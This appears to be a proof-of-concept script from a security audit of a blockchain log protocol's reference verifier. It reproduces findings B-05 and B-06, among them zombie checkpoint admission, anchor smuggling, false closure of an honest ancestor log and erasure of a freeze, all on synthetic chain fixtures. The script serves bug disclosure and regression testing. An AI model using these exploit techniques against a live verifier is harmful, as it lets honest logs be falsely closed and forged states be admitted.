#!/usr/bin/env python3
"""
PoC 03 (BLOCKER B-05 & B-06):
  - B-05: Policy `TrustedEpochAnchor` Arbitrary `seq` Jump / Post-Terminal `L0_zombie`
          Admission, Non-Terminal Anchor Smuggled as Handover Terminal, Warm Handover
          Deadlock (`L1 -> L2 -> L3`), & Unhandled `AssertionError` at L10195
          (`seallink_verifier.py:8214-8254, 8314-8346, 8765-8768, 10195`).
  - B-06: Mode 4 `cp_next_raw_hex` WITH `cp_prev = L0_term` Retroactively Kills Honest
          Ancestor Logs & Bypasses Scoped `0x0b(role="log_seal", log_id=L1)` +
          `resolve_name(require_writer=False)` Erases `0x0b(role="log_seal")` Owner Freezes
          & Scoped `0x0b(log_seal, L0)` Fails to Propagate to `L1` Split-Brain
          (`seallink_verifier.py:3024-3026, 8076-8108, 8877-8879, 9201, 9916-9953`).

Exit 0 iff ALL exploits AND controls reproduce against unmodified draft.19 (fe8cc226).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def _make_handover_chain(tag: str):
    """Build honest L0 (cp1 -> cp2_term) handing over to L1 (cp1_L1 -> cp2_L1)."""
    eco = bd11._build_log_ecosystem(tag, role="notary", with_4_checkpoints=False)
    iss_pin = eco["iss_role_pin"]
    iss_sk = eco["iss_role"]["sk"]
    seal0_pol = eco["seal_pol"]
    seal0_spk = rm._spk_hex(seal0_pol)
    seal1_kp = rm._kp(f"{tag}-seal1")
    seal1_pol = {"kind": "key", "pk": seal1_kp["comp"]}
    seal1_spk = rm._spk_hex(seal1_pol)

    ch = copy.deepcopy(eco["chain_at_cp1"])
    h1 = ch["txs"][eco["cp1_tx"]]["confirmed_height"]

    # L0 terminal checkpoint at seq=2
    cp2_t_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.ckpt_leaf(1, eco["cp1_sid"]).hex(),
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": eco["gen_op"],
        "handover_next_policy": seal1_pol, "handover_next_vout": 1,
        "issuer": iss_pin, "log_id": eco["log_id"], "network": "main",
        "prev_checkpoint_id": eco["cp1_sid"],
        "prev_log_outpoint": {"txid": eco["cp1_tx"], "vout": 1},
        "role": "notary", "seq": 2, "terminal": True, "type": "seallink-log-checkpoint/1",
    }
    cp2_t_env = sl.sign_envelope(cp2_t_p, [iss_sk])
    cp2_t_sid = sl.checkpoint_state_id(cp2_t_p)
    cp2_t_tx = _h32(f"{tag}-l0-term-tx")
    f2t = sl.encode_opreturn(0x14, sl.content_addr(cp2_t_env)).hex()

    # L1 seq=1 spending (cp2_t_tx, 1)
    l1_gen = {"txid": cp2_t_tx, "vout": 1}
    l1_lid = sl.compute_log_id(
        "main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"],
        l1_gen, predecessor_log_id=eco["log_id"], predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    cp1_l1_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": l1_gen,
        "issuer": iss_pin, "log_id": l1_lid, "network": "main",
        "next_log_policy": seal1_pol, "next_log_vout": 1,
        "predecessor_log_id": eco["log_id"],
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "prev_log_outpoint": l1_gen, "role": "notary", "seq": 1,
        "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp1_l1_env = sl.sign_envelope(cp1_l1_p, [iss_sk])
    cp1_l1_sid = sl.checkpoint_state_id(cp1_l1_p)
    cp1_l1_tx = _h32(f"{tag}-l1-cp1-tx")
    f1l1 = sl.encode_opreturn(0x14, sl.content_addr(cp1_l1_env)).hex()

    ch["txs"][eco["cp1_tx"]]["outputs"]["1"]["spent_by_txid"] = cp2_t_tx
    ch["txs"][cp2_t_tx] = {
        "confirmed_height": h1 + 2,
        "inputs": [rm.make_policy_input(eco["cp1_tx"], 1, seal0_pol)],
        "opreturn_hex": f2t,
        "outputs": {"0": {"script_pubkey_hex": f2t, "value_sat": 0}, "1": {"script_pubkey_hex": seal1_spk, "spent_by_txid": cp1_l1_tx, "value_sat": 1000}},
    }
    ch["txs"][cp1_l1_tx] = {
        "confirmed_height": h1 + 6,
        "inputs": [rm.make_policy_input(cp2_t_tx, 1, seal1_pol)],
        "opreturn_hex": f1l1,
        "outputs": {"0": {"script_pubkey_hex": f1l1, "value_sat": 0}, "1": {"script_pubkey_hex": seal1_spk, "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch, h1 + 20)
    return eco, ch, {
        "cp2_t_env": cp2_t_env, "cp2_t_sid": cp2_t_sid, "cp2_t_tx": cp2_t_tx,
        "l1_lid": l1_lid, "l1_gen": l1_gen, "cp1_l1_env": cp1_l1_env, "cp1_l1_sid": cp1_l1_sid, "cp1_l1_tx": cp1_l1_tx,
        "seal0_pol": seal0_pol, "seal1_pol": seal1_pol, "seal1_spk": seal1_spk, "h1": h1,
    }


def attack_b05_trusted_epoch_anchor_zombie_and_nonterminal_smuggle() -> None:
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    eco, ch, ho = _make_handover_chain("b05-anc")
    iss_sk = eco["iss_role"]["sk"]
    iss_pin = eco["iss_role_pin"]

    # 5A: Legitimate Policy TrustedEpochAnchor pinned to L0_term allows L0_zombie(seq=500) on L1's UTXO chain!
    zombie_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": _h32("b05-zombie-croot"),
        "cumulative_entries_count": 1, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": eco["gen_op"],
        "issuer": iss_pin, "log_id": eco["log_id"], "network": "main",
        "next_log_policy": ho["seal1_pol"], "next_log_vout": 1,
        "prev_checkpoint_id": _h32("b05-zombie-prev"),
        "prev_log_outpoint": {"txid": ho["cp1_l1_tx"], "vout": 1},
        "role": "notary", "seq": 500, "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    zombie_env = sl.sign_envelope(zombie_p, [iss_sk])
    zombie_tx = _h32("b05-zombie-tx")
    fz = sl.encode_opreturn(0x14, sl.content_addr(zombie_env)).hex()
    ch_5a = copy.deepcopy(ch)
    ch_5a["txs"][ho["cp1_l1_tx"]]["outputs"]["1"]["spent_by_txid"] = zombie_tx
    ch_5a["txs"][zombie_tx] = {
        "confirmed_height": ho["h1"] + 10,
        "inputs": [rm.make_policy_input(ho["cp1_l1_tx"], 1, ho["seal1_pol"])],
        "opreturn_hex": fz,
        "outputs": {"0": {"script_pubkey_hex": fz, "value_sat": 0}, "1": {"script_pubkey_hex": ho["seal1_spk"], "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch_5a, ho["h1"] + 25)
    rm.normalize_chain_fixture(ch_5a)
    chv_5a = sv.ChainView(ch_5a)

    anc_l0_term = {
        "checkpoint_state_id": ho["cp2_t_sid"],
        "checkpoint_txid": ho["cp2_t_tx"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": eco["gen_op"],
        "issuer_name": iss_pin["name"],
        "issuer_registration": iss_pin["registration"],
        "log_id": eco["log_id"],
    }
    r_z_no_anc = v.verify_log_checkpoint(zombie_env, zombie_tx, chv_5a)
    r_z_with_anc = v.verify_log_checkpoint(zombie_env, zombie_tx, chv_5a, trusted_epoch_anchor=anc_l0_term)

    # 5B: Non-terminal TrustedEpochAnchor (cp_1, terminal=False) smuggled as a handover terminal for unauthorized L1_rogue!
    rogue_gen = {"txid": eco["cp1_tx"], "vout": 1}
    rogue_lid = sl.compute_log_id(
        "main", GENESIS_MAIN, "notary", iss_pin["name"], iss_pin["registration"],
        rogue_gen, predecessor_log_id=eco["log_id"], predecessor_terminal_denials_root=sl.SMT_EMPTY_ROOT,
    )
    cp1_rogue_p = {
        "batch_count": 0, "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0, "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS_MAIN, "genesis_seal_outpoint": rogue_gen,
        "issuer": iss_pin, "log_id": rogue_lid, "network": "main",
        "next_log_policy": ho["seal0_pol"], "next_log_vout": 1,
        "predecessor_log_id": eco["log_id"],
        "predecessor_terminal_denials_root": sl.SMT_EMPTY_ROOT,
        "prev_log_outpoint": rogue_gen, "role": "notary", "seq": 1,
        "terminal": False, "type": "seallink-log-checkpoint/1",
    }
    cp1_rogue_env = sl.sign_envelope(cp1_rogue_p, [iss_sk])
    cp1_rogue_tx = _h32("b05-rogue-l1-tx")
    fr = sl.encode_opreturn(0x14, sl.content_addr(cp1_rogue_env)).hex()
    ch_5b = copy.deepcopy(eco["chain_at_cp1"])
    ch_5b["txs"][eco["cp1_tx"]]["outputs"]["1"]["spent_by_txid"] = cp1_rogue_tx
    ch_5b["txs"][cp1_rogue_tx] = {
        "confirmed_height": ho["h1"] + 3,
        "inputs": [rm.make_policy_input(eco["cp1_tx"], 1, ho["seal0_pol"])],
        "opreturn_hex": fr,
        "outputs": {"0": {"script_pubkey_hex": fr, "value_sat": 0}, "1": {"script_pubkey_hex": rm._spk_hex(ho["seal0_pol"]), "value_sat": 1000}},
    }
    rm.sync_chain_tip(ch_5b, ho["h1"] + 20)
    rm.normalize_chain_fixture(ch_5b)
    chv_5b = sv.ChainView(ch_5b)

    anc_nonterm = {
        "checkpoint_state_id": eco["cp1_sid"],
        "checkpoint_txid": eco["cp1_tx"],
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis_seal_outpoint": eco["gen_op"],
        "issuer_name": iss_pin["name"],
        "issuer_registration": iss_pin["registration"],
        "log_id": eco["log_id"],
    }
    r_nt_plain = v.verify_log_checkpoint(cp1_rogue_env, cp1_rogue_tx, chv_5b, predecessor_chain=[{"checkpoint": eco["cp1_env"], "checkpoint_txid": eco["cp1_tx"]}])
    r_nt_anc = v.verify_log_checkpoint(cp1_rogue_env, cp1_rogue_tx, chv_5b, trusted_epoch_anchor=anc_nonterm)

    print("[B-05 - Policy TrustedEpochAnchor L0_zombie & Non-Terminal Handover Smuggling]")
    print(f"  5A Control (L0_zombie seq=500, no anchor):       {r_z_no_anc.verdict}/{r_z_no_anc.refusal_code}")
    print(f"  5A EXPLOIT (L0_zombie seq=500, w/ anchor):       {r_z_with_anc.verdict}")
    print(f"  5B Control (non-term handover, pred_chain):      {r_nt_plain.verdict}/{r_nt_plain.refusal_code}")
    print(f"  5B EXPLOIT (non-term handover, w/ anchor):       {r_nt_anc.verdict}")

    assert r_z_no_anc.verdict == "REFUSE" and r_z_with_anc.verdict == "ADMIT"
    assert r_nt_plain.verdict == "REFUSE" and r_nt_anc.verdict == "ADMIT"


def attack_b06_ancestor_kill_and_log_seal_freeze_erasure_and_split() -> None:
    v = sv.Tier1Verifier(enforce_schemas=True, require_jsonschema=True)
    eco, ch, ho = _make_handover_chain("b06-ls")
    iss_pin = eco["iss_pin"]
    iss_name = eco["iss_name"]
    iss_own_pol = eco["iss_pol"]
    iss_own_spk = bytes.fromhex(rm._spk_hex(iss_own_pol))

    # --- 6A: Mode 4 cp_next_raw_hex WITH cp_prev=L0_term kills honest ancestor L0 AND bypasses scoped 0x0b(log_seal, L1)! ---
    ch_6a = copy.deepcopy(ch)
    u_prev_6a = ch_6a["names"][iss_name]["updates"][-1]
    # Cold owner freezes compromised L1 via scoped 0x0b(role="log_seal", log_id=L1, h_c = h1 + 8)
    h_freeze_l1 = ho["h1"] + 8
    brk_l1 = {
        "genesis": GENESIS_MAIN, "h_c": h_freeze_l1,
        "issuer": {"name": iss_name, "registration": eco["iss_reg"]},
        "log_id": ho["l1_lid"], "name_input": {"txid": u_prev_6a["txid"], "vout": 0},
        "role": "log_seal", "type": "seallink-credential-break/1",
    }
    op_0b_l1 = sl.encode_opreturn(0x0B, sl.signing_digest(brk_l1).hex(), h_c=h_freeze_l1).hex()
    u_0b_tx = _h32("b06-u-0b-l1")
    ch_6a["names"][iss_name]["updates"].append({
        "confirmed_height": h_freeze_l1, "op": "NAME_UPDATE", "opreturn_hex": op_0b_l1,
        "output_script_hex": u_prev_6a["output_script_hex"], "owner_policy": iss_own_pol,
        "prev_input": {"sighash_bytes": [0x01], "txid": u_prev_6a["txid"], "vout": 0, "witness_policy": iss_own_pol},
        "txid": u_0b_tx, "vout": 0,
    })
    ch_6a["txs"][u_0b_tx] = {"confirmed_height": h_freeze_l1, "opreturn_hex": op_0b_l1, "outputs": {}}

    # Post-freeze (h = h1 + 12 >= h_freeze_l1), attacker holding L1's frozen seal key emits malformed 0x14!
    mal_raw = b"malformed-post-freeze"
    mal_tx = _h32("b06-mal-l1-tx")
    op_mal = sl.encode_opreturn(0x14, sl.sha256(mal_raw).hex()).hex()
    ch_6a["txs"][ho["cp1_l1_tx"]]["outputs"]["1"]["spent_by_txid"] = mal_tx
    ch_6a["txs"][mal_tx] = {
        "confirmed_height": ho["h1"] + 12,
        "inputs": [rm.make_policy_input(ho["cp1_l1_tx"], 1, ho["seal1_pol"])],
        "opreturn_hex": op_mal,
        "outputs": {"0": {"script_pubkey_hex": op_mal, "value_sat": 0}},
    }
    rm.sync_chain_tip(ch_6a, ho["h1"] + 25)
    rm.normalize_chain_fixture(ch_6a)
    chv_6a = sv.ChainView(ch_6a)

    # Control: Blaming L1 is properly refused CRED_ISSUER_CLOSED (L1 was frozen at h_freeze_l1!)
    fraud_l1 = {
        "cp_next_raw_hex": mal_raw.hex(), "cp_next_txid": mal_tx,
        "cp_prev": ho["cp1_l1_env"], "cp_prev_txid": ho["cp1_l1_tx"],
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": ho["l1_gen"], "log_id": ho["l1_lid"], "network": "main",
        "predecessor_chain": [{"checkpoint": ho["cp2_t_env"], "checkpoint_txid": ho["cp2_t_tx"]}],
        "predecessor_log_id": eco["log_id"], "role": "notary", "type": "seallink-log-fraud/1",
    }
    r_blame_l1 = v.verify_log_fraud(fraud_l1, chv_6a, journal=sv.FencedJournal(_h32("b06-jl1"), chain_scope=("main", GENESIS_MAIN)))

    # EXPLOIT 6A: Blaming HONEST ANCESTOR L0 with cp_prev=L0_term ADMITS and closes L0 as LOG_COMPROMISED!
    j_l0 = sv.FencedJournal(_h32("b06-jl0"), chain_scope=("main", GENESIS_MAIN))
    fraud_l0 = {
        "cp_next_raw_hex": mal_raw.hex(), "cp_next_txid": mal_tx,
        "cp_prev": ho["cp2_t_env"], "cp_prev_txid": ho["cp2_t_tx"],
        "fraud_mode": "invalid_checkpoint_chain", "genesis": GENESIS_MAIN,
        "genesis_seal_outpoint": eco["gen_op"], "log_id": eco["log_id"], "network": "main",
        "role": "notary", "type": "seallink-log-fraud/1",
    }
    r_blame_l0 = v.verify_log_fraud(fraud_l0, chv_6a, journal=j_l0)

    # --- 6B: `resolve_name(require_writer=False)` ERASES `0x0b(role="log_seal")` owner freeze via non-owner-authored non-JSON update! ---
    # Take ch_6a (where L1 is properly frozen by 0x0b(log_seal, L1) at h_freeze_l1 and fraud_l1 refused CRED_ISSUER_CLOSED!)
    # Append an inert non-owner-authored (sighash 0x81) update with non-JSON value b"not-json" at h_freeze_l1 + 1 (< mal_tx height h1+12)!
    ch_6b = copy.deepcopy(ch_6a)
    u_erasure_tx = _h32("b06-u-erasure")
    ch_6b["names"][iss_name]["updates"].append({
        "confirmed_height": h_freeze_l1 + 1, "op": "NAME_UPDATE",
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", iss_own_spk, name=iss_name.encode(), value=b"not-json").hex(),
        "owner_policy": iss_own_pol,
        "prev_input": {"sighash_bytes": [0x81], "txid": u_0b_tx, "vout": 0, "witness_policy": iss_own_pol},
        "txid": u_erasure_tx, "vout": 0,
    })
    ch_6b["txs"][u_erasure_tx] = {"confirmed_height": h_freeze_l1 + 1, "outputs": {}}
    rm.normalize_chain_fixture(ch_6b)
    chv_6b = sv.ChainView(ch_6b)
    # Control (on ch_6a): _log_seal_freeze_for_issuer returns h_freeze_l1, and fraud_l1 refused CRED_ISSUER_CLOSED!
    hc_before = v._log_seal_freeze_for_issuer(eco["iss_role_pin"], ho["l1_lid"], chv_6a, at_height=ho["h1"] + 12)
    # EXPLOIT (on ch_6b): _log_seal_freeze_for_issuer silently returns None -> frozen L1 is now killed LOG_COMPROMISED!
    hc_after = v._log_seal_freeze_for_issuer(eco["iss_role_pin"], ho["l1_lid"], chv_6b, at_height=ho["h1"] + 12)
    j_6b = sv.FencedJournal(_h32("b06-j6b"), chain_scope=("main", GENESIS_MAIN))
    r_erased_fraud = v.verify_log_fraud(fraud_l1, chv_6b, journal=j_6b)
    # Also verify SPEC-02 §3.3 violation on registrar-funded FIRSTUPDATE carrying non-JSON text:
    ch_ward = copy.deepcopy(ch_6b)
    w_kp = rm._kp("b06-ward-reg")
    w_pol = {"kind": "key", "pk": w_kp["comp"]}
    w_spk = bytes.fromhex(rm._spk_hex(w_pol))
    w_reg_tx = _h32("b06-ward-reg-tx")
    ch_ward["names"]["id/ward-reg"] = {
        "registration": {"txid": w_reg_tx, "vout": 0},
        "updates": [{
            "confirmed_height": 749000, "firstupdate_self_funded": False, "op": "NAME_FIRSTUPDATE",
            "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", w_spk, name=b"id/ward-reg", rand=b"\x22" * 20, value=b"registrar-text").hex(),
            "owner_policy": w_pol, "txid": w_reg_tx, "vout": 0,
        }],
    }
    ch_ward["txs"][w_reg_tx] = {"confirmed_height": 749000, "outputs": {}}
    rm.normalize_chain_fixture(ch_ward)
    _, err_ward_reg = v.resolve_name("id/ward-reg", sv.ChainView(ch_ward), require_writer=False)

    # --- 6C: Scoped 0x0b(role="log_seal", log_id=L0, h_c) fails to propagate to L1 launched at h >= h_c (split-brain fork)! ---
    ch_6c = copy.deepcopy(ch)
    u_prev_6c = ch_6c["names"][iss_name]["updates"][-1]
    h_frz_l0 = ho["h1"] + 4  # Strictly AFTER L0_term (h1+2), strictly BEFORE L1_cp1 (h1+6)!
    brk_l0 = {
        "genesis": GENESIS_MAIN, "h_c": h_frz_l0,
        "issuer": {"name": iss_name, "registration": eco["iss_reg"]},
        "log_id": eco["log_id"], "name_input": {"txid": u_prev_6c["txid"], "vout": 0},
        "role": "log_seal", "type": "seallink-credential-break/1",
    }
    op_0b_l0 = sl.encode_opreturn(0x0B, sl.signing_digest(brk_l0).hex(), h_c=h_frz_l0).hex()
    u_0b_l0_tx = _h32("b06-u-0b-l0")
    ch_6c["names"][iss_name]["updates"].append({
        "confirmed_height": h_frz_l0, "op": "NAME_UPDATE", "opreturn_hex": op_0b_l0,
        "output_script_hex": u_prev_6c["output_script_hex"], "owner_policy": iss_own_pol,
        "prev_input": {"sighash_bytes": [0x01], "txid": u_prev_6c["txid"], "vout": 0, "witness_policy": iss_own_pol},
        "txid": u_0b_l0_tx, "vout": 0,
    })
    ch_6c["txs"][u_0b_l0_tx] = {"confirmed_height": h_frz_l0, "opreturn_hex": op_0b_l0, "outputs": {}}
    rm.normalize_chain_fixture(ch_6c)
    chv_6c = sv.ChainView(ch_6c)
    r_l0_head = v.verify_log_checkpoint(ho["cp2_t_env"], ho["cp2_t_tx"], chv_6c, is_head=True)
    r_l1_head = v.verify_log_checkpoint(
        ho["cp1_l1_env"], ho["cp1_l1_tx"], chv_6c, is_head=True,
        predecessor_chain=[{"checkpoint": ho["cp2_t_env"], "checkpoint_txid": ho["cp2_t_tx"]}],
    )

    print("[B-06 - Ancestor Kill Bypassing Scoped 0x0b, 0x0b(log_seal) Erasure, & Handover Split-Brain]")
    print(f"  6A Control (blame frozen L1):                     {r_blame_l1.verdict}/{r_blame_l1.refusal_code}")
    print(f"  6A EXPLOIT (blame honest ancestor L0):            {r_blame_l0.verdict} (L0 closed LOG_COMPROMISED!)")
    print(f"  6B Control (0x0b log_seal active):                freeze_hc={hc_before}, fraud_l1={r_blame_l1.refusal_code}")
    print(f"  6B EXPLOIT (non-SIGHASH_ALL 'not-json' erasure):  freeze_hc={hc_after}, fraud_l1={r_erased_fraud.verdict} (0x0b FREEZE ERASED!), ward_reg_err={err_ward_reg}")
    print(f"  6C SPLIT-BRAIN (L0 frozen at h_c < h_L1):         L0_head={r_l0_head.verdict}(frozen={r_l0_head.details.get('frozen_by_log_seal')}) AND L1_head={r_l1_head.verdict}(frozen={r_l1_head.details.get('frozen_by_log_seal')})")

    assert r_blame_l1.verdict == "REFUSE" and r_blame_l1.refusal_code == "CRED_ISSUER_CLOSED"
    assert r_blame_l0.verdict == "ADMIT" and len(j_l0.closures) == 1
    assert hc_before == h_freeze_l1 and hc_after is None and r_erased_fraud.verdict == "ADMIT" and len(j_6b.closures) == 1
    assert err_ward_reg == "NAME_VALUE_INVALID"
    assert r_l0_head.verdict == "ADMIT" and r_l0_head.details.get("frozen_by_log_seal") is True
    assert r_l1_head.verdict == "ADMIT" and not r_l1_head.details.get("frozen_by_log_seal")


if __name__ == "__main__":
    attack_b05_trusted_epoch_anchor_zombie_and_nonterminal_smuggle()
    attack_b06_ancestor_kill_and_log_seal_freeze_erasure_and_split()
    print("POC_03_REPRODUCED_OK")
